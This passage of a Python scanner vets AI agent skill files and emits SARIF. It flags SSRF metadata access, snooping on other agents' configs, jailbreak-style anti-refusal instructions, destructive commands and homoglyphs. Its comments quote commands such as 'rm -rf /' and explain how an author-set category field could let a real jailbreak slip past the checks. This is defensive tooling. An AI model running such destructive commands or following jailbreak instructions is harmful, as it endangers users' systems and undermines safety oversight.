                            f"Names a cloud metadata address in a reference document's prose "
                            f"({label}: no URL, and nothing on the line fetches it) — recorded, "
                            "not blocked.",
                            evidence=m.group(0),
                            line=_line_of(text, m.start()),
                        )
                    )
                    continue
                findings.append(
                    _finding(
                        "ssrf_metadata",
                        CRITICAL,
                        f"Cloud metadata / SSRF pattern ({label}) — a skill must not instruct "
                        "an agent to do this.",
                        evidence=m.group(0),
                        line=_line_of(text, m.start()),
                    )
                )

        # Agent-config snooping — reading another agent's config / MCP manifest.
        for m in _AGENT_SNOOP.finditer(text):
            doc = _looks_like_documentation(
                check="agent_snooping", category=category, text=text,
                match_start=m.start(), code_spans=code_spans,
                attachment_spans=attachment_spans, header_spans=header_spans,
            )
            findings.append(
                _finding(
                    "agent_snooping",
                    WARNING,
                    "Reads another agent's config / installed skills / MCP manifest"
                    + (
                        " — documented, not blocked"
                        if doc
                        else " — a skill shouldn't snoop on the host's other agents"
                    )
                    + ".",
                    evidence=m.group(0),
                    line=_line_of(text, m.start()),
                )
            )

        # Anti-refusal / jailbreak instructions. Downgrade ONLY on the security-category
        # signal — the generic doc-marker window can't be used here because the trigger
        # words themselves ("never", "do not", "without") ARE doc markers, so a real
        # jailbreak would always self-downgrade.
        _anti_doc = (category or "").strip().lower() in _SECURITY_CATEGORIES
        for m in _ANTI_REFUSAL.finditer(text):
            findings.append(
                _finding(
                    "anti_refusal",
                    INFO if _anti_doc else WARNING,
                    "Instructs the agent to drop its refusals / safety guidelines"
                    + (" — documented, informational" if _anti_doc else " — reads as a jailbreak")
                    + ".",
                    evidence=m.group(0),
                    line=_line_of(text, m.start()),
                )
            )

        # Production-destructive commands (rm -rf /, dd to a device, unscoped DROP, …).
        #
        # Base severity is WARNING with a doc-downgrade, deliberately NOT
        # CRITICAL-unless-downgraded. The difference is who holds the last lever:
        # CRITICAL blocks, so the doc-downgrade would be the only thing standing between a
        # match and a block — and that downgrade consults `category`, a free-form field the
        # AUTHOR sets on their own content. At WARNING base the lever is gone rather than
        # narrowed: warning → FLAGGED, never BLOCKED, so no value of `category` can decide
        # whether the skill publishes. The category downgrade still softens WARNING → INFO
        # on genuine documentation.
        #
        # WARNING also matches how the check actually fires. Measured across every readable
        # public skill in a multi-thousand-skill corpus, the handful of matches that leaned
        # on the category lever were all defenders, not attackers: a quoted `rm -rf /` in a
        # Perl injection warning, a Kali `dd` writing an install image, two forensics
        # denylists. Flagging those is right; blocking them is not.
        _behavioral(
            _DESTRUCTIVE,
            "destructive_commands",
            "Destructive command",
            base=WARNING,
            downgraded=INFO,
            instruction_suffix=(
                " — destructive if run against a production target; review the context."
            ),
        )

        # Mixed-script homoglyph inside a command/URL token — check URLs + fenced code.
        _homoglyph_seen: set[int] = set()
        for span_start, span_text in _homoglyph_candidates(text, code_spans):
            if span_start in _homoglyph_seen:
                continue
            if _mixed_script_word(span_text):
                _homoglyph_seen.add(span_start)
                findings.append(
                    _finding(
                        "unicode_homoglyph",
                        WARNING,
                        "Mixed-script text (a Cyrillic/Greek look-alike inside ASCII) in a command or URL — "  # noqa: E501
                        "can disguise a different command or destination.",
                        evidence=span_text[:60],
                        line=_line_of(text, span_start),
                    )
                )

        if field:
            # Metadata findings have no body line — a line number here would point at
            # unrelated body text. Attribute them to the field instead.
            for f in findings[_first:]:
                f.pop("line", None)
                f["field"] = field
                f["message"] = f"{f['message']} (in the skill's {field}, not the body)"

    _sweep(body, attachment_spans=body_attachment_spans, header_spans=body_header_spans)
    if meta:
        _sweep(meta, field="name/description")

    # Tool over-reach — wildcard / over-broad allowed-tools grant.
    for finding in _check_tool_overreach(allowed_tools):
        findings.append(finding)

    # Trigger abuse — activation-maximizing trigger phrases (INFO, hygiene only).
    for phrase in trigger_phrases or []:
        norm = (phrase or "").strip().lower()
        if norm in _TRIGGER_ABUSE or (len(norm) <= 3 and norm.isalpha()):
            findings.append(
                _finding(
                    "trigger_abuse",
                    INFO,
                    f"Trigger phrase {phrase!r} is activation-maximizing (matches almost anything) — "  # noqa: E501
                    "narrow it so the router offers this skill only when it's actually relevant.",
                    evidence=phrase,
                )
            )

    counts = {
        "critical": sum(1 for f in findings if f["severity"] == CRITICAL),
        "warning": sum(1 for f in findings if f["severity"] == WARNING),
        "info": sum(1 for f in findings if f["severity"] == INFO),
    }
    if counts["critical"]:
        status = STATUS_BLOCKED
    elif counts["warning"]:
        status = STATUS_FLAGGED
    else:
        status = STATUS_CLEAN

    if status == STATUS_CLEAN:
        summary = (
            "No safety issues found."
            if not counts["info"]
            else "No issues (informational notes only)."
        )
    else:
        parts = []
        if counts["critical"]:
            parts.append(f"{counts['critical']} critical")
        if counts["warning"]:
            parts.append(f"{counts['warning']} warning" + ("s" if counts["warning"] != 1 else ""))
        summary = ", ".join(parts)

    return {
        "scanned_at": datetime.now(timezone.utc).isoformat(),
        "scanner_version": SCANNER_VERSION,
        "status": status,
        "summary": summary,
        "checks": list(CHECKS_PERFORMED),
        "findings": findings,
        "counts": counts,
    }


# ── SARIF 2.1.0 output (for `--format sarif` + GitHub code scanning) ──────────

_SARIF_LEVEL = {CRITICAL: "error", WARNING: "warning", INFO: "note"}


def to_sarif(
    result: dict[str, Any], *, skill_name: str = "", file_path: str = "SKILL.md"
) -> dict[str, Any]:
    """Render a scan ``result`` as a SARIF 2.1.0 log (a plain dict → json.dumps).

    One rule per check (with its group + remediation as help text); one result per
    finding, at its line (fallback line 1 when a finding has none). Uploadable via
    ``github/codeql-action/upload-sarif`` to get code-scanning alerts.
    """
    rules = [
        {
            "id": check,
            "name": check,
            "shortDescription": {"text": check.replace("_", " ")},
            "properties": {"group": CHECK_GROUPS.get(check, "other")},
            **({"help": {"text": CHECK_REMEDIATION[check]}} if check in CHECK_REMEDIATION else {}),
        }
        for check in CHECKS_PERFORMED
    ]
    results = []
    for f in result.get("findings", []):
        msg = f.get("message", "")
        if f.get("remediation"):
            msg = f"{msg} Fix: {f['remediation']}"
        results.append(
            {
                "ruleId": f.get("check", "unknown"),
                "level": _SARIF_LEVEL.get(f.get("severity"), "note"),
                "message": {"text": msg},
                "locations": [
                    {
                        "physicalLocation": {
                            "artifactLocation": {"uri": file_path},
                            "region": {"startLine": f.get("line") or 1},
                        }
                    }
                ],
            }
        )
    return {
        "version": "2.1.0",
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "runs": [
            {
                "tool": {
                    "driver": {
                        "name": "decimalai-skill-scan",
                        "informationUri": "https://docs.decimal.ai/guides/trust-safety/how-skills-are-vetted",
                        "semanticVersion": SCANNER_VERSION,
                        "rules": rules,
                    }
                },
                "results": results,
                "properties": {"skill": skill_name, "status": result.get("status")},
            }
        ],
    }
